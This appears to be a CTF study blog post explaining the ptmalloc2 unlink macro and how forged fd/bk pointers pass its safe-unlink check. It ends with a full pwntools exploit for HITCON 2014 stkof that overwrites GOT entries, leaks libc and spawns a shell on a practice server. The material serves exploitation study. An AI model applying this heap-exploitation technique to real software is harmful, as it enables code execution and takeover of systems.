---
title: "Unlink in ptmalloc2 and the HITCON 2014 stkof Challenge"
description: ""
pubDatetime: 2026-02-11 12:28:00
tags: ["Heap","unlink","Pwn"]
categories: ['Heap']
---

## Overview

1. Unlinking removes a free chunk from a list. In the case shown here, the allocator removes a chunk from the unsorted bin, merges it with a newly freed **physically adjacent** chunk in either direction, then puts the larger chunk back into the unsorted bin.
2. A forged free chunk with crafted `fd` and `bk` links can pass the consistency check. In the example below, unlinking writes `p - 0x18` into the slot holding `p`, which can lead to an **arbitrary write**.
3. An off-by-null, off-by-one, or heap overflow can corrupt the in-use flag.

### Reading the source

```c
/* Inside _int_free in malloc.c */
/* p points to the current malloc_chunk. */
if (!prev_inuse(p)) {
      prevsize = p->prev_size;
      size += prevsize;
// Move the chunk pointer back to the preceding chunk.
      p = chunk_at_offset(p, -((long) prevsize)); 
     
      unlink(p, bck, fwd);
}   
```

1. The allocator checks the P bit in the current chunk. A clear bit means the preceding chunk is free, so backward consolidation can proceed.

2. It reads `prev_size` and adds it to the current size. Subtracting that previous size from the address being freed moves `p` back to the start of the preceding chunk.

```c
prevsize = p->prev_size;
size += prevsize;  
```

3. Finally, it unlinks that preceding chunk as part of the merge.

```c
// The relevant definitions
#define chunk_at_offset(p, s)  ((mchunkptr) (((char *) (p)) + (s))) 
/* Unlink removes P from the doubly linked list. BK and FD are temporary variables. */
#define unlink(P, BK, FD) {                                            \
    FD = P->fd;                                   \
    BK = P->bk;                                   \
    if (__builtin_expect (FD->bk != P || BK->fd != P, 0))                      
             malloc_printerr (check_action, "corrupted double-linked list", P, AV);
    FD->bk = BK;                                  \
    BK->fd = FD;                                  \
    ...
}
```

Here is how the unlink macro works.

1. Read `fd` and `bk` at the new chunk address into temporary variables.

2. Check that `FD->bk` and `BK->fd` both point back to the chunk. If either check fails, stop.

```c
if (__builtin_expect (FD->bk != P || BK->fd != P, 0))                      
   	malloc_printerr (check_action, "corrupted double-linked list", P, AV);
```

3. Otherwise, assign `BK` to `FD->bk` and `FD` to `BK->fd`.

![](./images/heap-ptmalloc2-unlink/unlinkc.png)


## The unlink check in the challenge

The example uses the following layout.

1. `chunk = 0x0602280`. The slot at `chunk` holds the address `P` of the chunk we are merging into, so `*chunk = P`.
2. P_fd = chunk - 0x18 = 0x0602268
3. P_bk = chunk - 0x10 = 0x0602270

> The offsets `0x18` and `0x10` come from the layout of a ptmalloc chunk **before it is freed and linked into a bin**.
>
> ```c
> struct malloc_chunk {
>     size_t      prev_size;  // Offset 0x00, meaningful if the preceding chunk is free
>     size_t      size;       // Offset 0x08, includes the flags
>     struct malloc_chunk* fd;   // Offset 0x10, used in bins
>     struct malloc_chunk* bk;   // Offset 0x18
>     // ... fd_nextsize and bk_nextsize follow for large bins
> };
> ```
>
> Recall the last step above. Once the check passes, the allocator stores `BK` in `FD->bk` and `FD` in `BK->fd`.

### Tracing the check

```c
define unlink(P, BK, FD) {                                            \
    FD = P->fd;                                   \FD = 0x602268
    BK = P->bk;                                   \BK = 0x602270
    if (__builtin_expect (FD->bk != P || BK->fd != P, 0))    \FD->bk  = *(0x602268+0x18) | *(0x602280) = P 
	\ BK->fd = *(0x602270+0x10) = *(0x602280) = P, check passed!
             malloc_printerr (check_action, "corrupted double-linked list", P, AV);
    FD->bk = BK;                                  \*(0x602268+0x18) | *(0x602280)  = 0x602270
    BK->fd = FD;                                  \ *(0x602270+0x10) | *(0x602280) = 0x602268
    ...
}
```

1. The two conditions `FD->bk == P` and `BK->fd == P` amount to `*(P_fd + 0x18) == P` and `*(P_bk + 0x10) == P`.
2. The example uses the following values.

```text
P_fd = P - 0x18
P_bk = P - 0x10
```

Substituting gives the following result.

```text
FD = P - 0x18
FD->bk = (P - 0x18) + 0x18 = P → the slot holds P (check passed)

BK = P - 0x10
BK->fd = (P - 0x10) + 0x10 = P → the slot holds P (check passed)
```

In short, **the example sets `P->fd` to `P - 0x18` and `P->bk` to `P - 0x10`. Both back-link checks pass, and the final write leaves `P - 0x18` in `*P`.**



## 2014 HITCON stkof

1. Set up the heap layout.
2. Construct a fake chunk.
3.  fd/bk = ptr-0x18/ptr-0x10
4. Change `prev_size` and `size` in the next chunk.
5.  Let unlink update the global pointer.
6.  Update the GOT entry.
7.  Leak the address, then get a shell.

**Challenge script**

```python
from pwn import *

from LibcSearcher import *
context.log_level = 'debug'

#libc = ELF('./libc.so.6')
#sh = process("./stkof")
sh = remote("node5.buuoj.cn",25830)
stkof = ELF('./stkof')
head = 0x602140
def malloc(size):
    sh.sendline(b'1')
    sh.sendline(str(size))
    sh.recvuntil(b'OK\n')

def edit(idx,size,content):
    sh.sendline(b'2')
    sh.sendline(str(idx))
    sh.sendline(str(size))
    sh.send(content)
    sh.recvuntil('OK\n')

def free(idx):
    sh.sendline(b'3')
    sh.sendline(str(idx))


malloc(0x100)   
malloc(0x30)    
malloc(0x80)   

payload = p64(0)        #pre_size = 0
payload += p64(0x20)    #fake size
payload += p64(head + 0x10 - 0x18) 
payload += p64(head + 0x10 - 0x10) 
payload += p64(0x20)    

payload = payload.ljust(0x30,b'a')
payload += p64(0x30)   

payload += p64(0x90)    

edit(2, len(payload), payload) 

free(3) 
sh.recvuntil('OK\n')

payload2 = b'a' * 8 + p64(stkof.got['free']) + p64(stkof.got['puts']) + p64(stkof.got['atoi'])

edit(2,len(payload2),payload2)   
payload3 = p64(stkof.plt['puts'])

edit(0,len(payload3),payload3)    

free(1)                     

puts_addr = u64(sh.recvuntil('\nOK\n', drop=True).ljust(8,b'\x00'))    
#
# libc_base = puts_addr - libc.symbols['puts']
# binsh_addr = libc_base + next(libc.search(b'/bin/sh'))
# system_addr = libc_base + libc.symbols['system']
#
libc = LibcSearcher('puts',puts_addr)
libc_base = puts_addr - libc.dump('puts')
system_addr = libc_base + libc.dump('system')

payload4 = p64(system_addr)
binsh_addr =libc_base + libc.dump('str_bin_sh')

edit(2, len(payload4), payload4)
sh.send(p64(binsh_addr))
sh.interactive()
```


## References
- CTF-Wiki
	- [Unlink](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/unlink/#2014-hitcon-stkof)
- CSDN
  - [Unlink Explained in Plain English](https://hollk.blog.csdn.net/article/details/108481889?spm=1001.2014.3001.5502)
  - [Heap Overflows and Unlink in bamboobox](https://blog.csdn.net/fzucaicai/article/details/129705468)
- CNBlogs
  - [Unlink and HITCON 2014 stkof](https://www.cnblogs.com/lordtianqiyi/articles/16345374.html)
  - [Heap Chunks and the Mechanics of Unlink](https://www.cnblogs.com/nemuzuki/p/17286811.html)
- Blogs
  - [Pwn – Heap Unlink](https://iyheart.github.io/2024/10/11/CTFblog/PWN%E7%B3%BB%E5%88%97blog/Linux_pwn/2.%E5%A0%86%E7%B3%BB%E5%88%97/PWN%E5%A0%86unlink/)
  - [Heap Overflow Exploitation](https://jimi-lab.github.io/2025/08/18/%E5%A0%86%E6%BA%A2%E5%87%BA%E5%88%A9%E7%94%A8%E6%89%8B%E6%B3%95/)
  - [Heap Overflows and Unlink with a BUUCTF Example](https://www.nan0in27.cn/p/%E5%A0%86%E6%BA%A2%E5%87%BAunlink%E6%BC%8F%E6%B4%9E%E6%94%BB%E5%87%BBbuu%E4%B8%BE%E4%BE%8B/)
  - [Using Unlink in a Heap Overflow](https://zicai.github.io/wooyun_articles/drops/%E5%A0%86%E6%BA%A2%E5%87%BA%E7%9A%84unlink%E5%88%A9%E7%94%A8%E6%96%B9%E6%B3%95.html)
  - [CTF Writeup - HITCON CTF 2014 stkof or the "unexploitable" heap overflow ?](https://github.com/acama/acez.re/blob/main/CTF%20Writeup%20-%20HITCON%20CTF%202014%20stkof%20or%20the%20%22unexploitable%22%20heap%20overflow%20%3F.md)
- Xianzhi

  - [Getting Started with the Heap – Unlink and Common Challenges](https://xz.aliyun.com/news/5361)

- Kanxue

  - [Heap Study Notes – Unlink Attacks](https://bbs.kanxue.com/thread-289464.htm)

- Bilibili

  - [Star Alliance Security – Pwn Lesson 20, Unlink](https://www.bilibili.com/video/BV11q4y1E7E2?vd_source=03d433e8ec785208bc57517d4c340d73)
